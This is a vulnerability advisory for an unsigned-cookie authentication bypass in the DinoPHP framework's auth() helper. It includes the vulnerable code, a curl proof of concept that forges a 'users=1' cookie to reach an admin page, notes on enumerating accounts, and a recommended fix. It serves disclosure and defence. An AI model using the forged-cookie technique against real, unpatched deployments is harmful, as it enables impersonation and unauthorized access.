# Authentication Bypass via Unsigned Cookie in DinoPHP `auth()` Helper

| Field | Value |
|---|---|
| Product | DinoPHP (`dinophp/dinophp`) |
| Repository | https://github.com/DinoPHP/DinoPHP |
| Package | https://packagist.org/packages/dinophp/dinophp |
| Affected Versions | `1.0.1`, `1.0.2` (latest release, commit `6108e27`) |
| Status | Unpatched (repository archived on 2026-12-15) |
| CVE | Pending |
| Component | `src/Helpers/helper.php`, function `auth()` |
| CWE | CWE-565 (Reliance on Cookies without Validation and Integrity Checking) |
| Severity | Critical — CVSS 3.1 **9.1** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`) |
| Attack Vector | Remote, unauthenticated, no user interaction |
| Reporter | Pakin Kornthamonphokin |
| Disclosure Date | 2026-12-20 |

## Summary

`auth('users')` returns the user whose ID is in the `users` cookie, and the cookie is not signed or validated. Any remote unauthenticated visitor can send `Cookie: users=1` and be treated as user `1`.

## Vulnerable Code

`src/Helpers/helper.php`, lines 138-141:

```php
function auth($table) {
	$auth = DinoPHP\Session\Session::get($table) ?: DinoPHP\Cookie\Cookie::get($table);
	return DinoPHP\Database\Database::table($table)->where('id', '=', $auth)->first();
}
```

If the session has no user (which is true for every visitor who is not logged in), the `?:` falls back to `Cookie::get($table)`. That function (`src/Cookie/Cookie.php`, line 46) returns `$_COOKIE[$key]` directly without any signature or integrity check, so the client-supplied ID is used straight in the database lookup.

The default welcome route does not call `auth()`, and the attacker does not need the application to set the cookie. Because the fallback is built into the helper itself, any DinoPHP application that calls `auth()` is affected.

## Test Setup

- DinoPHP `1.0.2`, extracted via `git archive` of tag `1.0.2` (commit `6108e27`), dependencies installed with `composer install` from the shipped lock file
- PHP `8.0.30`, Apache `2.4.56` with stock `php.ini-production`, MariaDB `11.8`
- Served at `http://127.0.0.1:8090/dinophp/public/`
- `users` table:

  | id | name | email | role |
  |---|---|---|---|
  | 1 | admin | admin@example.test | admin |
  | 2 | alice | alice@example.test | user |

- Two routes using `auth()` as intended (a current-user endpoint and an admin page):

```php
Route::get('/me', function () {
	$u = auth('users');
	return ['logged_in_as' => $u ?: null];
});

Route::get('/admin', function () {
	$user = auth('users');
	if (! $user || $user->role !== 'admin') { http_response_code(403); return 'Forbidden: admins only'; }
	return 'Admin panel - welcome ' . $user->name . ' (' . $user->email . ')';
});
```

*Note: Dynamic reproduction below was performed on `1.0.2` (commit `6108e27`).*

## Proof of Concept

Responses below were captured on `2026-12-08 21:14 UTC`.

### 1. Recon: confirm the target runs DinoPHP

```text
$ curl -s -i [http://127.0.0.1:8090/dinophp/public/](http://127.0.0.1:8090/dinophp/public/)
HTTP/1.1 200 OK
X-Powered-By: DinoPHP
Set-Cookie: PHPSESSID=782enppamvii1t3aq3eat21b26; path=/
Content-Type: text/html; charset=UTF-8

<title>Welcome Page | DinoPHP Framework</title> ...
```

The framework sends `X-Powered-By: DinoPHP` on every response (`src/Bootstrap/App.php`, line 28), making it straightforward to fingerprint.

### 2. Baseline: no login means no access

```text
$ curl -s -i [http://127.0.0.1:8090/dinophp/public/admin](http://127.0.0.1:8090/dinophp/public/admin)
HTTP/1.1 403 Forbidden
X-Powered-By: DinoPHP
Content-Type: text/html; charset=UTF-8

Forbidden: admins only
```

```text
$ curl -s -i [http://127.0.0.1:8090/dinophp/public/me](http://127.0.0.1:8090/dinophp/public/me)
HTTP/1.1 200 OK
X-Powered-By: DinoPHP
Content-Type: text/html; charset=UTF-8

{"logged_in_as":null}
```

### 3. Exploit: send one forged cookie and act as admin

```text
$ curl -s -i -H 'Cookie: users=1' [http://127.0.0.1:8090/dinophp/public/admin](http://127.0.0.1:8090/dinophp/public/admin)
HTTP/1.1 200 OK
X-Powered-By: DinoPHP
Content-Type: text/html; charset=UTF-8

Admin panel - welcome admin (admin@example.test)
```

```text
$ curl -s -i -H 'Cookie: users=1' [http://127.0.0.1:8090/dinophp/public/me](http://127.0.0.1:8090/dinophp/public/me)
HTTP/1.1 200 OK
X-Powered-By: DinoPHP
Content-Type: text/html; charset=UTF-8

{"logged_in_as":{"id":"1","name":"admin","email":"admin@example.test","role":"admin"}}
```

No username, password, or valid session is required.

### 4. Account enumeration via sequential IDs

```text
$ curl -s -i -H 'Cookie: users=2' [http://127.0.0.1:8090/dinophp/public/me](http://127.0.0.1:8090/dinophp/public/me)
HTTP/1.1 200 OK

{"logged_in_as":{"id":"2","name":"alice","email":"alice@example.test","role":"user"}}
```

```text
$ curl -s -i -H 'Cookie: users=2' [http://127.0.0.1:8090/dinophp/public/admin](http://127.0.0.1:8090/dinophp/public/admin)
HTTP/1.1 403 Forbidden

Forbidden: admins only
```

When authenticated as user `2` (`alice`, role `user`), the application's own role check properly blocks access to `/admin`. The flaw lies solely in how `auth()` trusts the unsigned cookie. Because IDs are typically sequential, attackers can iterate through accounts (`users=1`, `users=2`, `users=3`, etc.).

## Impact

An attacker can impersonate any user, including administrators, in any DinoPHP application that relies on `auth()` to identify the current user, gaining full access to all data and actions permitted to those accounts.

## Recommended Fix

Trust only the server-side session and remove the cookie fallback:

```php
function auth($table) {
	$id = DinoPHP\Session\Session::get($table);
	if (empty($id)) {
		return null;
	}
	return DinoPHP\Database\Database::table($table)->where('id', '=',$id)->first();
}
```

If "remember me" functionality is needed, do not store the user ID in a cookie. Store a cryptographically random token (`bin2hex(random_bytes(32))`), save its hash in the `users` table, and verify it with `hash_equals()` before establishing a session. Call `session_regenerate_id(true)` on login.

## Disclosure Timeline

- **2026-12-08 21:14 UTC (`2026-12-09 04:14 ICT`):** Verified vulnerability locally against DinoPHP `1.0.2`.
- **2026-12-08 21:27 UTC (`2026-12-09 04:27 ICT`):** Reported the vulnerability to the maintainer via email and reached out on the repository the same day.
- **2026-12-15 08:30 UTC (`2026-12-15 15:30 ICT`):** Sent a final follow-up email stating a planned public disclosure date of `2026-12-24 02:00 UTC` (`09:00 ICT`).
- **2026-12-15:** Repository owner archived `DinoPHP/DinoPHP` as read-only with no patch released and no reply.
- **2026-12-20:** Published this advisory ahead of the originally scheduled date because the repository was archived without a fix.

## References

- https://github.com/DinoPHP/DinoPHP
- https://packagist.org/packages/dinophp/dinophp